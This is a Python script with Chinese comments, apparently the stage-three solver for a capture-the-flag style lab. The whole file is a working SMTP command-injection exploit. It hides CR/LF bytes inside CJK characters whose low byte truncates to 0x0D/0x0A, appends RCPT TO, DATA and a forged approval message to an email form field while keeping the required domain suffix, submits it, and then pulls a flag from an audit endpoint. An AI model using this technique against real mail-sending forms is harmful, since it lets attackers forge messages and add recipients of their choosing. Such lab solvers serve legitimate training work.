#!/usr/bin/env python3
"""Stage 3 参考实现：邮件字段注入并查询 reconciliation。

脚本默认参数对应常见三阶段网关布局，可直接运行；实际接口路径、
字段值和业务后缀以侦察结果为准，通过命令行参数覆盖。
"""

from __future__ import annotations

import argparse
import http.client
import json
import re
import sys
from urllib.parse import urlencode, urlsplit


def _low_byte_char(code: int) -> str:
    for cp in range(0x4E00, 0x9FFF + 1):
        if (cp & 0xFF) == code:
            return chr(cp)
    raise ValueError(f"找不到低字节为 0x{code:02x} 的字符")


def crlf_chars() -> str:
    """返回两个字符，低 8 位分别为 0x0D 和 0x0A。"""
    return _low_byte_char(0x0D) + _low_byte_char(0x0A)


def build_email(crlf: str, recipient: str, suffix: str = "@partners.corp") -> str:
    """构造保持业务后缀、但包含 SMTP 命令序列的邮箱字符串。"""
    return (
        "review@partners.corp>"
        + crlf + f"RCPT TO:<{recipient}>"
        + crlf + "DATA"
        + crlf + "Subject: Onboarding Approval"
        + crlf + crlf + "PROCUREMENT-APPROVED"
        + crlf + "."
        + crlf + "QUIT"
        + crlf + suffix
    )


def main() -> int:
    parser = argparse.ArgumentParser(description="Stage 3 参考实现：邮件字段注入")
    parser.add_argument("--base", default="http://127.0.0.1:48080", help="目标根地址")
    parser.add_argument("--submit-path", default="/stage3/requests", help="提交接口")
    parser.add_argument("--reconcile-path", default="/stage3/api/reconciliation", help="审计查询接口")
    parser.add_argument("--company", default="Northline Components", help="company 字段")
    parser.add_argument("--contact", default="Taylor Morgan", help="contact 字段")
    parser.add_argument("--recipient", default="audit@external.example", help="注入的收件人")
    parser.add_argument("--email-suffix", default="@partners.corp", help="业务校验要求的后缀")
    parser.add_argument("--dry-run", action="store_true", help="只打印邮箱结构，不发送")
    args = parser.parse_args()

    parts = urlsplit(args.base)
    host = parts.hostname
    if not host:
        print(json.dumps({"stage": 3, "ok": False, "error": "base 缺少主机名"}, ensure_ascii=False))
        return 2
    port = parts.port or (443 if parts.scheme == "https" else 80)

    crlf = crlf_chars()
    email = build_email(crlf, args.recipient, args.email_suffix)
    body = urlencode({
        "company": args.company,
        "contact": args.contact,
        "email": email,
    }).encode("utf-8")
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "Content-Length": str(len(body)),
    }

    if args.dry_run:
        print(json.dumps({
            "stage": 3,
            "dry_run": True,
            "email_repr": repr(email),
            "ends_with_suffix": email.endswith(args.email_suffix),
            "body_preview": body.decode("utf-8", "replace")[:1200],
        }, ensure_ascii=False, indent=2))
        return 0

    try:
        conn = http.client.HTTPConnection(host, port, timeout=15)
        conn.request("POST", args.submit_path, body=body, headers=headers)
        response = conn.getresponse()
        submit_status = response.status
        submit_body = response.read().decode("utf-8", "replace")
        conn.close()
    except Exception as exc:  # noqa: BLE001
        print(json.dumps({"stage": 3, "ok": False, "error": f"提交失败：{exc}"}, ensure_ascii=False))
        return 1

    result = {
        "stage": 3,
        "submit_status": submit_status,
        "submit_body": submit_body[:2000],
        "recipient": args.recipient,
    }

    query = urlencode({"recipient": args.recipient})
    try:
        conn = http.client.HTTPConnection(host, port, timeout=15)
        conn.request("GET", f"{args.reconcile_path}?{query}")
        response = conn.getresponse()
        reconcile_body = response.read().decode("utf-8", "replace")
        result["reconcile_status"] = response.status
        result["reconcile_body"] = reconcile_body[:2000]
        conn.close()
    except Exception as exc:  # noqa: BLE001
        result["reconcile_error"] = str(exc)
        reconcile_body = ""

    match = re.search(r"[A-Za-z0-9_]+_stage_3\{[^}\r\n]+\}", reconcile_body)
    if not match:
        match = re.search(r"[A-Za-z0-9_]+_stage_3\{[^}\r\n]+\}", submit_body)
    if match:
        result["ok"] = True
        result["proof"] = match.group(0)
    else:
        result["ok"] = False
        result["hint"] = "未找到 stage3 proof；检查 recipient 编码、查询参数名或注入内容"

    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0 if result["ok"] else 1


if __name__ == "__main__":
    sys.exit(main())
